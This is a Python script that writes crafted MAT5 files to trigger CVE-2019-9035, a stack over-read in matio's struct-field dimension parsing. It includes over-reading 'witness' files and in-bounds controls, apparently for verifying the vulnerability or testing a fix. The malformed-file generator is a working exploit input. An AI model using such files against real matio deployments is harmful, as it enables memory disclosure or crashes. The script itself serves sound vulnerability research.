#!/usr/bin/env python3
"""Generate crafted MAT5 files that probe the ReadNextStructField dims copy loop.

Usage: python3 structfield_make_witness.py OUTDIR

Each file is a compressed (MAT_T_COMPRESSED) top-level MAT5 struct variable with
one field.  The struct's internal zlib stream is built so that the field-0
dimensions subelement is the LAST thing in the decompressed stream: when
InflateRankDims reads the 8-byte dimensions tag the deflate stream ends, so the
first inflate returns a non-Z_OK status (Z_STREAM_END) with the tag written but
*dims left NULL.  The caller then sets dims = uncomp_buf + 2 (do_clean == 0)
while fields[i]->rank = uncomp_buf[1] / 4 is taken unbounded from the file, which
is the CVE-2019-9035 stack over-read condition after the InflateRankDims refactor
(upstream a0539135).  The bytecount in the field-0 dims tag selects rank, so the
same template produces an over-reading case (rank > 14) and in-bounds controls.

This generator writes, for the given field-0 dims bytecount B (rank = B/4):
  w_rankN      : stream ends at the field-0 dims tag  -> do_clean == 0, rank = N
  c_small_rankN: field-0 dims tag has a valid dims payload following it in the
                 stream (bytecount small, <= 56) so the stack branch is taken
                 in bounds -> do_clean == 0, rank <= 14 (control)
All little-endian; MATIO_PLATFORM endian marker 0x4d49 so byteswap == 0.
"""
import os
import struct
import sys
import zlib

MAT_T_INT8 = 1
MAT_T_INT32 = 5
MAT_T_UINT32 = 6
MAT_T_MATRIX = 14
MAT_T_COMPRESSED = 15
MAT_C_STRUCT = 2
MAT_C_DOUBLE = 6


def u32(v):
    return struct.pack('<I', v & 0xffffffff)


def header():
    h = b'MATLAB 5.0 MAT-file, crafted witness for matio.cve-2019-9035'
    h = h + b' ' * (116 - len(h))
    h += b' ' * 8                      # subsys offset
    h += struct.pack('<H', 0x0100)     # version
    h += struct.pack('<H', 0x4d49)     # endian 'IM' -> byteswap 0
    assert len(h) == 128, len(h)
    return h


def struct_stream(field0_dims_bytecount, trailing_dims=b'', end_after_dims=True):
    """Uncompressed bytes of the top-level struct matrix element."""
    s = b''
    # top-level var tag
    s += u32(MAT_T_MATRIX) + u32(256)
    # top-level array flags: MAT_T_UINT32 tag, 8 bytes flags, class = STRUCT
    s += u32(MAT_T_UINT32) + u32(8) + u32(MAT_C_STRUCT) + u32(0)
    # top-level dims: INT32 tag, bytecount 8 -> rank 2, dims (1,1)
    s += u32(MAT_T_INT32) + u32(8) + u32(1) + u32(1)
    # top-level name: INT8, length 0 (empty)
    s += u32(MAT_T_INT8) + u32(0)
    # --- ReadNextStructField ---
    # field name length (packed small: byte count 4 in high 16 bits, type INT32),
    # value = fieldname_size = 8
    s += u32((4 << 16) | MAT_T_INT32) + u32(8)
    # field names tag: INT8, nbytes = nfields*fieldname_size = 8 -> nfields 1
    s += u32(MAT_T_INT8) + u32(8)
    # the one field name, 8 bytes, null padded
    s += b'f\x00\x00\x00\x00\x00\x00\x00'
    # --- field 0 ---
    s += u32(MAT_T_MATRIX) + u32(200)                       # var tag
    s += u32(MAT_T_UINT32) + u32(8) + u32(MAT_C_DOUBLE) + u32(0)  # array flags
    s += u32(MAT_T_INT32) + u32(field0_dims_bytecount)      # dims tag <-- target
    if not end_after_dims:
        s += trailing_dims
    return s


def wrap(stream_bytes):
    comp = zlib.compress(stream_bytes, 9)
    return header() + u32(MAT_T_COMPRESSED) + u32(len(comp)) + comp


def data_error_witness(low_byte=0xff):
    """The leftover witness: InflateRankDims produces the field-0 dims tag and then
    the deflate stream hits a data error, so it returns with *dims NULL
    (do_clean == 0) while uncomp_buf holds (MAT_T_INT32, low_byte) and
    fields[i]->rank = low_byte / 4.  The over-read then reads uncomp_buf[2+j]."""
    prefix = u32(MAT_T_MATRIX) + u32(256)
    prefix += u32(MAT_T_UINT32) + u32(8) + u32(MAT_C_STRUCT) + u32(0)
    prefix += u32(MAT_T_INT32) + u32(8) + u32(1) + u32(1)
    prefix += u32(MAT_T_INT8) + u32(0)
    prefix += u32((4 << 16) | MAT_T_INT32) + u32(8)
    prefix += u32(MAT_T_INT8) + u32(8)
    prefix += b'f\x00\x00\x00\x00\x00\x00\x00'
    prefix += u32(MAT_T_MATRIX) + u32(200)
    prefix += u32(MAT_T_UINT32) + u32(8) + u32(MAT_C_DOUBLE) + u32(0)
    # field-0 dims tag: type INT32, then only the low byte of the byte count,
    # so the inflate writes uncomp_buf[0]=INT32 and the low byte of uncomp_buf[1]
    prefix += bytes([MAT_T_INT32, 0, 0, 0, low_byte])
    co = zlib.compressobj(9)
    comp = co.compress(prefix) + co.flush(zlib.Z_FULL_FLUSH)
    comp += b'\x11\x22\x33\x44\x55\x66'   # garbage after the flush -> Z_DATA_ERROR
    return header() + u32(MAT_T_COMPRESSED) + u32(len(comp)) + comp


def main():
    out = sys.argv[1]
    os.makedirs(out, exist_ok=True)
    # The leftover witness (do_clean == 0, rank = 0xff/4 = 63).
    open(os.path.join(out, 'w_dataerr'), 'wb').write(data_error_witness())
    # Over-read witnesses: stream ends at the field-0 dims tag, do_clean == 0.
    for rank in (15, 16, 64, 256):
        bc = rank * 4
        open(os.path.join(out, f'w_rank{rank}'), 'wb').write(
            wrap(struct_stream(bc, end_after_dims=True)))
    # Control: a small-rank dims subelement with its payload present (stack
    # branch, do_clean == 0, in bounds).
    for rank in (2, 14):
        bc = rank * 4
        dims = b''.join(u32(1) for _ in range(rank))
        # pad dims payload to a multiple of 8 bytes as the format expects
        if len(dims) % 8:
            dims += b'\x00' * (8 - len(dims) % 8)
        # add a trailing var-name tag so the stream does not end at the dims tag
        trailing = dims + u32(MAT_T_INT8) + u32(0)
        open(os.path.join(out, f'c_small_rank{rank}'), 'wb').write(
            wrap(struct_stream(bc, trailing_dims=trailing, end_after_dims=False)))
    print('wrote', sorted(os.listdir(out)))


if __name__ == '__main__':
    main()
